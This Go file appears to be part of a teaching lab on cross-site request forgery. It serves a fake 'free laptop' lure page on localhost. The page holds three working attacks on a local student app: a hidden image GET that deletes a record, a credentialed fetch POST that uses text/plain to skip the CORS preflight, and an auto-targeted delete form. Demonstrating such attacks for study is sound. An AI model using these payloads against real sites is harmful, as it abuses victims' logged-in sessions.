// A pretend malicious website. Run it in a SECOND terminal: go run ./cmd/evil
// Then open http://localhost:9000 in the same browser where you are logged in.
package main

import (
	"fmt"
	"log"
	"net/http"
)

const page = `<!DOCTYPE html>
<html>
<head><title>You won a free laptop!</title></head>
<body style="font-family: sans-serif; text-align: center; margin-top: 15vh;">
 <h1>Congratulations! You won a free laptop!</h1>
 
 <!-- Attack 1: an invisible image. The browser "loads" it with a GET request. -->
 <img src="http://localhost:8080/delete?id=2" width="1" height="1">
 
 <!-- Attack 2: a script that POSTs JSON to the API using the visitor's cookie. -->
 <script>
 fetch("http://localhost:8080/api/students", {
   method: "POST",
   credentials: "include",
   headers: { "Content-Type": "text/plain" }, // text/plain avoids the CORS preflight
   body: JSON.stringify({ nim: "6660001", name: "HACKED", major_id: 1 })
 });
 </script>
 
 <!-- Attack 3: a form that POSTs to the delete route when the visitor clicks. -->
 <form method="POST" action="http://localhost:8080/delete?id=3">
   <input type="hidden" name="id" value="3">
   <button id="claim" style="font-size: 1.5em; padding: 10px 30px;">Claim your prize</button>
 </form>
</body>
</html>`

func main() {
	http.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprint(w, page)
	})
	log.Println("Evil site running at http://localhost:9000")
	log.Fatal(http.ListenAndServe(":9000", nil))
}
